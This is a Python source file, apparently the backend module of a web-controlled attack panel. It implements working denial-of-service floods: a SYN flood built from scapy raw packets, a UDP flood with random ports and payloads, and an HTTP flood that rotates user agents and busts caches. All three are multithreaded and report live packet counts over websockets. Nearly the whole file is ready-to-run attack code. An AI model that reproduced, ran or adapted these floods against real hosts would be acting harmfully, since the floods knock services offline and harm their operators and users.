import random
import time
import requests
import asyncio
import os
import threading
from scapy.all import IP, TCP, UDP, send, conf
from app.websocket.manager import manager

# Global control event - threading.Event so sync workers can safely read it
stop_event = threading.Event()

conf.L3socket = conf.L3socket

# ---------------------------------------------
# SYN FLOOD
# ─────────────────────────────────────────────
def _syn_worker_sync(target_ip: str, port: int, timeout: float, speed_delay: float, counter: list, lock: threading.Lock):
    import socket as py_socket
    sent = 0
    use_socket_fallback = False
    while time.time() < timeout and not stop_event.is_set():
        packet_sent = False
        if not use_socket_fallback:
            try:
                sport = random.randint(1024, 65535)
                packet = IP(dst=target_ip) / TCP(sport=sport, dport=port, flags="S")
                send(packet, verbose=False)
                packet_sent = True
            except Exception:
                use_socket_fallback = True

        if not packet_sent:
            try:
                sock = py_socket.socket(py_socket.AF_INET, py_socket.SOCK_STREAM)
                sock.setblocking(False)
                sock.connect_ex((target_ip, port))
                sock.close()
                packet_sent = True
            except Exception:
                pass

        if packet_sent:
            sent += 1
            with lock:
                counter[0] += 1
        if speed_delay > 0:
            time.sleep(speed_delay)
        else:
            time.sleep(0.002)
    return sent

async def _syn_worker(target_ip: str, port: int, timeout: float, speed_delay: float, counter: list, lock: threading.Lock):
    return await asyncio.to_thread(_syn_worker_sync, target_ip, port, timeout, speed_delay, counter, lock)

async def start_syn_flood(target_ip: str, duration: int, port: int = 80,
                          threads: int = 1, speed_delay: float = 0.0):
    stop_event.clear()
    timeout = time.time() + duration
    counter = [0]
    lock = threading.Lock()

    await manager.broadcast({
        "type": "ddos_status",
        "message": f"SYN Flood -> {target_ip}:{port} | Threads: {threads} | Delay: {speed_delay}s",
        "active": True
    })

    tasks_handles = [asyncio.create_task(_syn_worker(target_ip, port, timeout, speed_delay, counter, lock))
                     for _ in range(threads)]

    async def report_progress():
        while time.time() < timeout and not stop_event.is_set():
            await asyncio.sleep(0.5)
            with lock:
                current_count = counter[0]
            await manager.broadcast({"type": "ddos_packet", "target": target_ip, "count": current_count})

    reporter = asyncio.create_task(report_progress())
    results = await asyncio.gather(*tasks_handles, return_exceptions=True)
    reporter.cancel()

    total = sum(r for r in results if isinstance(r, int))
    status_msg = f"SYN Flood Halted. Real Packets Sent: {total}"
    if total == 0:
        status_msg += " (Warning: Ensure Npcap / Administrator privileges are active for Layer-3 SYN injection)"
    await manager.broadcast({
        "type": "ddos_status",
        "message": status_msg,
        "active": False
    })


# ---------------------------------------------
# UDP FLOOD
# ─────────────────────────────────────────────
def _udp_worker_sync(target_ip: str, port: int, timeout: float,
                     payload: bytes, speed_delay: float, counter: list, lock: threading.Lock):
    import socket as py_socket
    sent = 0
    # Create standard UDP socket as robust fallback
    raw_sock = None
    try:
        raw_sock = py_socket.socket(py_socket.AF_INET, py_socket.SOCK_DGRAM)
    except Exception:
        raw_sock = None

    while time.time() < timeout and not stop_event.is_set():
        dport = port if port != 0 else random.randint(1, 65535)
        packet_sent = False
        # Try standard UDP socket first (works across all OS without root)
        if raw_sock:
            try:
                raw_sock.sendto(payload, (target_ip, dport))
                packet_sent = True
            except Exception:
                packet_sent = False

        # Fallback to Scapy Layer-3 UDP packet
        if not packet_sent:
            try:
                packet = IP(dst=target_ip) / UDP(dport=dport) / payload
                send(packet, verbose=False)
                packet_sent = True
            except Exception:
                pass

        if packet_sent:
            sent += 1
            with lock:
                counter[0] += 1
        if speed_delay > 0:
            time.sleep(speed_delay)

    if raw_sock:
        try:
            raw_sock.close()
        except Exception:
            pass
    return sent

async def _udp_worker(target_ip: str, port: int, timeout: float,
                      payload: bytes, speed_delay: float, counter: list, lock: threading.Lock):
    return await asyncio.to_thread(_udp_worker_sync, target_ip, port, timeout, payload, speed_delay, counter, lock)

async def start_udp_flood(target_ip: str, duration: int, port: int = 0,
                          threads: int = 1, custom_payload: str = "",
                          speed_delay: float = 0.0):
    stop_event.clear()
    timeout = time.time() + duration
    payload_bytes = custom_payload.encode("utf-8") if custom_payload else os.urandom(1024)
    port_label = str(port) if port != 0 else "RANDOM"
    counter = [0]
    lock = threading.Lock()

    await manager.broadcast({
        "type": "ddos_status",
        "message": f"UDP Flood -> {target_ip}:{port_label} | Threads: {threads} | Payload: {len(payload_bytes)}B",
        "active": True
    })

    tasks_handles = [asyncio.create_task(_udp_worker(target_ip, port, timeout, payload_bytes, speed_delay, counter, lock))
                     for _ in range(threads)]

    async def report_progress():
        while time.time() < timeout and not stop_event.is_set():
            await asyncio.sleep(0.5)
            with lock:
                current_count = counter[0]
            await manager.broadcast({"type": "ddos_packet", "target": target_ip, "count": current_count})

    reporter = asyncio.create_task(report_progress())
    results = await asyncio.gather(*tasks_handles, return_exceptions=True)
    reporter.cancel()

    total = sum(r for r in results if isinstance(r, int))
    await manager.broadcast({
        "type": "ddos_status",
        "message": f"UDP Flood Stopped. Real Packets Sent: {total}",
        "active": False
    })


# ---------------------------------------------
# HTTP FLOOD
# ─────────────────────────────────────────────
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15) AppleWebKit/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X)",
    "curl/7.88.1",
]

def _http_worker_sync(target_ip: str, port: int, subsite: str, timeout: float,
                      wait_for_reply: bool, speed_delay: float, counter: list, lock: threading.Lock):
    sent = 0
    base = f"http://{target_ip}:{port}{subsite}" if port != 80 else f"http://{target_ip}{subsite}"
    while time.time() < timeout and not stop_event.is_set():
        try:
            headers = {
                "User-Agent": random.choice(USER_AGENTS),
                "Cache-Control": "no-cache",
                "Pragma": "no-cache",
                "Accept": "*/*",
            }
            buster = random.randint(100000, 999999)
            url = f"{base}?_={buster}"
            if wait_for_reply:
                requests.get(url, headers=headers, timeout=1.0)
            else:
                try:
                    requests.get(url, headers=headers, timeout=0.05)
                except Exception:
                    pass
            sent += 1
            with lock:
                counter[0] += 1
            if speed_delay > 0:
                time.sleep(speed_delay)
        except Exception:
            pass
    return sent

async def _http_worker(target_ip: str, port: int, subsite: str, timeout: float,
                       wait_for_reply: bool, speed_delay: float, counter: list, lock: threading.Lock):
    return await asyncio.to_thread(
        _http_worker_sync, target_ip, port, subsite, timeout, wait_for_reply, speed_delay, counter, lock
    )

async def start_http_flood(target_ip: str, duration: int, port: int = 80,
                           threads: int = 1, subsite: str = "/",
                           wait_for_reply: bool = False, speed_delay: float = 0.0):
    stop_event.clear()
    timeout = time.time() + duration
    counter = [0]
    lock = threading.Lock()

    await manager.broadcast({
        "type": "ddos_status",
        "message": (f"HTTP Flood -> {target_ip}:{port}{subsite} | "
                    f"Threads: {threads} | WaitReply: {wait_for_reply} | Delay: {speed_delay}s"),
        "active": True
    })

    tasks_handles = [asyncio.create_task(
        _http_worker(target_ip, port, subsite, timeout, wait_for_reply, speed_delay, counter, lock)
    ) for _ in range(threads)]

    async def report_progress():
        while time.time() < timeout and not stop_event.is_set():
            await asyncio.sleep(0.5)
            with lock:
                current_count = counter[0]
            await manager.broadcast({"type": "ddos_packet", "target": target_ip, "count": current_count})

    reporter = asyncio.create_task(report_progress())
    results = await asyncio.gather(*tasks_handles, return_exceptions=True)
    reporter.cancel()

    total = sum(r for r in results if isinstance(r, int))
    await manager.broadcast({
        "type": "ddos_status",
        "message": f"HTTP Flood Stopped. Real Requests Sent: {total}",
        "active": False
    })